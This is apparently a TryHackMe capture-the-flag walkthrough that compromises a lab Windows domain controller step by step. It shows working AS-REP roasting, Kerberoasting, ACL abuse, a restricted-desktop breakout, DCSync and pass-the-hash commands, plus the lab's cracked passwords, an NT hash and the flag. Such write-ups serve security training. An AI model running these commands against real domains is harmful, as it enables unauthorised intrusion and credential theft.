# TryHackMe - Operation Endgame - Walkthrough

> Sneaky Viper's domain (`thm.local`) is a single Windows Server 2019 Active Directory DC hosted in AWS. The goal is one flag. The path runs from an anonymous RID sweep all the way to Domain Admin, with a detour through a locked-down RDP desktop in the middle. I hit a lot of dead ends on this one, so I've left them in.

**Attack box:** WSL Kali over the THM VPN. The lab IP changed several times; substitute the current IP and keep a `/etc/hosts` line like `10.x.x.x AD.thm.local thm.local AD`.

---

## 1. Recon

Full TCP scan showed the classic DC fingerprint — 53, 88, 135, 139, 389, 445, 464, 593, 636, 3268/3269, 3389 (RDP), 9389 (ADWS), plus 80/443 (a web app) and 47001 (hardened WinRM). Note **5985 was closed** — that bites later.

```bash
nmap -Pn -p- --min-rate 3000 10.x.x.x
nxc smb 10.x.x.x
# (name:AD) (domain:thm.local) (signing:True) (Null Auth:True)
```

Signing is on — kills NTLM-relay-to-LDAP later.

## 2. Anonymous user enumeration

Null/guest auth let me RID-cycle the whole directory (~490 users):

```bash
nxc smb 10.x.x.x -u guest -p '' --rid-brute 3000 | grep SidTypeUser \
  | awk -F'\\' '{print $2}' | awk '{print $1}' > users.txt
```

## 3. AS-REP roast -> Kerberoast -> first crack

Five accounts had pre-auth disabled:

```bash
impacket-GetNPUsers thm.local/ -dc-ip 10.x.x.x -usersfile users.txt -no-pass -format hashcat -outputfile asrep.txt
# SHELLEY_BEARD, ISIAH_WALKER, QUEEN_GARNER, PHYLLIS_MCCOY, MAXINE_FREEMAN
```

**Dead end #1:** none of the five AS-REP hashes cracked (rockyou or best64). Parked them.

An account without pre-auth can request service tickets for others with no password, so I Kerberoasted through one:

```bash
impacket-GetUserSPNs thm.local/ -no-preauth SHELLEY_BEARD -usersfile users.txt -dc-host 10.x.x.x -outputfile kerb.txt
hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt
# CODY_ROY : MKO)mko0
```

Only CODY_ROY and CHRISTIAN_SANFORD had real SPNs. CHRISTIAN_SANFORD (admincount=1) never cracked — a dead end the whole room.

## 4. Password reuse -> ZACHARY_HUNT

```bash
nxc smb 10.x.x.x -u users.txt -p 'MKO)mko0' --continue-on-success | grep '[+]'
# CODY_ROY and ZACHARY_HUNT both valid
```

Neither was local admin. Pulled BloodHound (`-c DCOnly` over NTLM; UDP DNS timed out):

```bash
bloodhound-python -u CODY_ROY -p 'MKO)mko0' -d thm.local -ns 10.x.x.x -dc AD.thm.local --dns-tcp -c DCOnly --zip
```

## 5. The ACL chain: ZACHARY -> JERRI

Parsed the zip offline. Useful edge: **ZACHARY_HUNT -> GenericWrite -> JERRI_LANCASTER**. GenericWrite lets me set an SPN and Kerberoast (Shadow Creds was out — DC returns `KDC_ERR_PADATA_TYPE_NOSUPP`, no AD CS):

```bash
bloodyAD --host 10.x.x.x -d thm.local -u ZACHARY_HUNT -p 'MKO)mko0' set object JERRI_LANCASTER servicePrincipalName -v 'http/jerri.thm.local'
impacket-GetUserSPNs thm.local/ZACHARY_HUNT:'MKO)mko0' -dc-ip 10.x.x.x -request-user JERRI_LANCASTER -outputfile jerri.tgs
hashcat -m 13100 jerri.tgs /usr/share/wordlists/rockyou.txt
# JERRI_LANCASTER : lovinlife!
```

## 6. A long detour down the wrong rabbit holes

JERRI was in **Reader Admins** and **Remote Desktop Users**. `bloodyAD get writable` showed write over 12 Tier-1 accounts, `WriteOwner` on Reader Admins, `CreateChild` on the DNS zones. All of it dead-ended:

- **Dead end #2 — the 12 accounts.** The `unicodePwd: WRITE` was a false positive from *Everyone's* GenericWrite. Password reset was denied every way: SAMR (`net rpc password` -> Access Denied, no ForceChangePassword), LDAP replace (needs a sealed channel; 389 wouldn't seal, 636 filtered, Kerberos GSSAPI also failed). SPN-roasting all 12 cracked nothing. No onward ACLs/groups.
- **Dead end #3 — "Reader Admins" is a red herring.** No outbound edges, no privileged nesting, only member was JERRI. Not LAPS, not gMSA (none existed), no GPP cpasswords.
- **Dead end #4 — the privileged accounts.** `admincount=1` accounts were AdminSDHolder-protected. The `description` hints (`CHANGEME2023!`, `Pw MARGARITO_RESET_ASAP`) were stale decoys.

The only clearly *intentional* thing left was JERRI's RDP — the lockdown was the puzzle.

## 7. RDP as JERRI -> breaking out of the lockdown

```bash
xfreerdp3 /v:10.x.x.x /u:JERRI_LANCASTER /p:'lovinlife!' /d:thm.local /cert:ignore /dynamic-resolution
```

Every login threw **"We can't sign in to your account" -> temporary profile** (Close, not Sign out). cmd, Explorer, PowerShell, Win+R, and search were all blocked; IE ESC refused local paths.

The break was the **File Open dialog** (different code path than Explorer/IE-ESC):

1. IE -> **Ctrl+O** -> **Browse**, filter **All Files**.
2. Walked `C:\Users` (no JERRI profile — on `TEMP`; Administrator locked; Public empty).
3. In the **File name** box, typed an interpreter path SRP didn't cover and hit **Open**:

```
C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
```

PowerShell launched — SRP blocked `cmd`/`explorer` but not `powershell.exe` by full path.

## 8. Local enumeration -> the loot

JERRI's token was bare — no `SeImpersonate`/`SeBackup`/`AlwaysInstallElevated`, WMI denied, autologon password cleared. The win was a non-standard root folder:

```powershell
Get-ChildItem C:\Scripts,C:\Data -Recurse -Force
# C:\Scripts\syncer.ps1
Get-Content C:\Scripts\syncer.ps1
```

`syncer.ps1` held a cleartext credential for an AD replication task:

```
$Username = "SANFORD_DAUGHERTY"
$Password = "RESET_ASAP123"
...Sync-ADObject ... -Credential $Credential
```

SANFORD_DAUGHERTY was one of the `admincount=1` (Tier 0) accounts.

## 9. DCSync -> flag

```bash
nxc smb 10.x.x.x -u SANFORD_DAUGHERTY -p 'RESET_ASAP123'          # valid
impacket-secretsdump thm.local/SANFORD_DAUGHERTY:'RESET_ASAP123'@10.x.x.x -just-dc-user Administrator
# Administrator:500:...:e599bf2fe56d6a21b3a5487bb4761d1b:::
```

WMI exec was denied (DCOM locked), but as Administrator I just read the Desktop over `C$` with pass-the-hash:

```bash
smbclient //10.x.x.x/C$ -U 'Administrator%e599bf2fe56d6a21b3a5487bb4761d1b' --pw-nt-hash \
  -c 'cd Users\Administrator\Desktop; get "flag.txt.txt" /tmp/flag.txt'
cat /tmp/flag.txt
```

## Flag

```
THM{INFILTRATION_COMPLETE_OUR_COMMAND_OVER_NETWORK_ASSERTS}
```

---

## Credentials collected

| Account | Secret | How |
|---|---|---|
| CODY_ROY | `MKO)mko0` | Kerberoast (no-preauth) |
| ZACHARY_HUNT | `MKO)mko0` | password reuse |
| JERRI_LANCASTER | `lovinlife!` | ZACHARY GenericWrite -> targeted Kerberoast |
| SANFORD_DAUGHERTY | `RESET_ASAP123` | cleartext in `C:\Scripts\syncer.ps1` |
| Administrator | NT `e599bf2fe56d6a21b3a5487bb4761d1b` | DCSync via SANFORD |

## Takeaways

- Don't trust a suggestive group name ("Reader Admins") — verify what it grants. The real path was a scripted service account.
- bloodyAD's `get writable` over-reports `unicodePwd`; GenericWrite != password reset.
- The File Open dialog is a reliable SRP/kiosk breakout; SRP that blocks `cmd` often misses `powershell.exe` by full path.
- On a DC foothold, enumerate non-standard root folders early — a sync/logon script with embedded creds short-circuits the whole AD graph.
